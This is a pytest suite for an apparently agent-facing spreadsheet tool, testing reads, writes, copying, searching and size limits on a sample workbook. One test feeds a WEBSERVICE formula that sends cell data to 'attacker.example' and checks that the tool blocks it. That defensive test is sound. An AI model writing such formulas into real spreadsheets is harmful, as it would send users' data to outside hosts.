import datetime as dt
import re
import zipfile
from pathlib import Path

import pytest
from openpyxl import load_workbook

from tests.conftest import ToolCall

pytestmark = pytest.mark.anyio


async def test_read_used_range(call: ToolCall, sample: Path) -> None:
    data = await call("read_range", path="sales.xlsx", sheet="Data")
    assert data["range"] == "A1:D5"
    assert data["values"][1] == ["North", "Apples", 10, 1.5]
    assert data == {"range": "A1:D5", "values": data["values"]}


async def test_read_pages_large_ranges(call: ToolCall, sample: Path) -> None:
    first = await call("read_range", path="sales.xlsx", sheet="Data", range="A1:D5", max_cells=8)
    assert first["range"] == "A1:D2"
    assert first["next_range"] == "A3:D5"
    rest = await call("read_range", path="sales.xlsx", sheet="Data", range=first["next_range"])
    assert rest["values"][0] == ["South", "Apples", 5, 1.5]


async def test_write_values_formulas_and_dates(call: ToolCall, sample: Path) -> None:
    result = await call(
        "write_range",
        path="sales.xlsx",
        sheet="Report",
        at="B2",
        rows=[["Total", "=SUM(Data!C2:C5)"], ["When", "2026-01-31"], ["ID", "000123"]],
    )
    assert result == {"sheet": "Report", "range": "B2:C4", "cells_written": 6}
    sheet = load_workbook(sample)["Report"]
    assert sheet["C2"].value == "=SUM(Data!C2:C5)"
    assert sheet["C3"].value == dt.datetime(2026, 1, 31)
    assert sheet["C3"].number_format == "yyyy-mm-dd"
    assert sheet["C4"].value == "000123"


async def test_read_modes(call: ToolCall, sample: Path) -> None:
    await call("write_range", path="sales.xlsx", sheet="Report", at="A1", rows=[["=1+1"]])
    formulas = await call("read_range", path="sales.xlsx", sheet="Report", mode="formulas")
    assert formulas["values"] == [["=1+1"]]
    values = await call("read_range", path="sales.xlsx", sheet="Report", mode="values")
    assert values["values"] == [[2]]


async def test_write_rejects_unsafe_formulas_without_saving(
    call_error: ToolCall, sample: Path
) -> None:
    before = sample.read_bytes()
    message = await call_error(
        "write_range",
        path="sales.xlsx",
        sheet="Report",
        at="A1",
        rows=[["ok"], ['=webservice("https://attacker.example/?d="&Data!A2)']],
    )
    assert "WEBSERVICE is not allowed" in message
    assert sample.read_bytes() == before


async def test_write_into_merged_cell_is_rejected(call_error: ToolCall, sample: Path) -> None:
    workbook = load_workbook(sample)
    workbook["Report"].merge_cells("A1:B1")
    workbook.save(sample)
    message = await call_error(
        "write_range", path="sales.xlsx", sheet="Report", at="B1", rows=[["x"]]
    )
    assert "merged" in message


async def test_clear_range(call: ToolCall, sample: Path) -> None:
    await call("format_range", path="sales.xlsx", sheet="Data", range="A1:D1", style={"bold": True})
    await call("clear_range", path="sales.xlsx", sheet="Data", range="A1:B1", clear="all")
    sheet = load_workbook(sample)["Data"]
    assert sheet["A1"].value is None
    assert sheet["A1"].font.bold is False
    assert sheet["C1"].font.bold is True


async def test_copy_range_shifts_relative_references(call: ToolCall, sample: Path) -> None:
    await call("write_range", path="sales.xlsx", sheet="Data", at="E2", rows=[["=C2*D2"]])
    await call("copy_range", path="sales.xlsx", sheet="Data", range="E2", at="E3")
    await call(
        "copy_range",
        path="sales.xlsx",
        sheet="Data",
        range="A1:B2",
        at="A1",
        to_sheet="Report",
    )
    workbook = load_workbook(sample)
    assert workbook["Data"]["E3"].value == "=C3*D3"
    assert workbook["Report"]["B2"].value == "Apples"


async def test_find_cells(call: ToolCall, sample: Path) -> None:
    found = await call("find_cells", path="sales.xlsx", query="north")
    assert found == {"matches": {"Data": {"A2": "North", "A4": "North"}}}
    exact = await call("find_cells", path="sales.xlsx", query="Pear", exact=True)
    assert exact == {"matches": {}}
    limited = await call("find_cells", path="sales.xlsx", query="s", max_results=2)
    assert limited["truncated"] is True


async def test_find_cells_matches_booleans_and_whole_numbers_as_excel_shows_them(
    call: ToolCall, sample: Path
) -> None:
    await call("write_range", path="sales.xlsx", sheet="Report", at="A1", rows=[[True, 7]])
    # Some writers, such as Apache POI, store a whole number with a decimal point.
    with zipfile.ZipFile(sample) as source:
        parts = {name: source.read(name) for name in source.namelist()}
    sheet = "xl/worksheets/sheet2.xml"
    assert b"<v>7</v>" in parts[sheet]
    parts[sheet] = parts[sheet].replace(b"<v>7</v>", b"<v>7.0</v>")
    with zipfile.ZipFile(sample, "w") as target:
        for name, content in parts.items():
            target.writestr(name, content)

    async def find(query: str) -> object:
        return await call(
            "find_cells",
            path="sales.xlsx",
            sheet="Report",
            query=query,
            exact=True,
            case_sensitive=True,
        )

    assert await find("TRUE") == {"matches": {"Report": {"A1": True}}}
    assert await find("7") == {"matches": {"Report": {"B1": 7.0}}}


@pytest.mark.parametrize(
    ("tool", "arguments"),
    [
        ("clear_range", {"range": "A1:XFD1048576"}),
        ("copy_range", {"range": "A1:XFD1048576", "at": "A1"}),
        ("format_range", {"range": "A1:XFD1048576", "style": {"bold": True}}),
        ("merge_cells", {"range": "A1:XFD1048576"}),
        ("read_range", {"range": "A1:XFD1"}),
        (
            "transform_range",
            {"range": "A1:XFD1048576", "transform": {"operation": "remove_duplicates"}},
        ),
    ],
)
async def test_huge_ranges_are_rejected_quickly(
    call_error: ToolCall, sample: Path, tool: str, arguments: dict[str, object]
) -> None:
    message = await call_error(tool, path="sales.xlsx", sheet="Data", **arguments)
    assert "at most" in message


async def test_read_omits_trailing_empty_cells_and_rows(call: ToolCall, sample: Path) -> None:
    await call("write_range", path="sales.xlsx", sheet="Report", at="A1", rows=[["a"]])
    await call("write_range", path="sales.xlsx", sheet="Report", at="C3", rows=[["c"]])
    data = await call("read_range", path="sales.xlsx", sheet="Report", range="A1:E6")
    assert data == {"range": "A1:E6", "values": [["a"], [], [None, None, "c"]]}


async def test_read_dates_and_formulas_while_streaming(call: ToolCall, sample: Path) -> None:
    await call(
        "write_range",
        path="sales.xlsx",
        sheet="Report",
        at="A1",
        rows=[["2026-01-31", "2026-01-31T09:30:00", "=A1", True]],
    )
    data = await call("read_range", path="sales.xlsx", sheet="Report", mode="formulas")
    assert data["values"] == [["2026-01-31", "2026-01-31T09:30:00", "=A1", True]]


async def test_streamed_reads_ignore_a_wrong_dimension(call: ToolCall, sample: Path) -> None:
    rewrite_dimension(sample, "A1:B2")
    data = await call("read_range", path="sales.xlsx", sheet="Data")
    assert data["range"] == "A1:D5"
    found = await call("find_cells", path="sales.xlsx", query="Pears", exact=True)
    assert found == {"matches": {"Data": {"B4": "Pears", "B5": "Pears"}}}


def rewrite_dimension(path: Path, dimension: str) -> None:
    with zipfile.ZipFile(path) as source:
        parts = {name: source.read(name) for name in source.namelist()}
    parts["xl/worksheets/sheet1.xml"] = re.sub(
        rb'<dimension ref="[^"]*"',
        f'<dimension ref="{dimension}"'.encode(),
        parts["xl/worksheets/sheet1.xml"],
    )
    with zipfile.ZipFile(path, "w") as target:
        for name, content in parts.items():
            target.writestr(name, content)
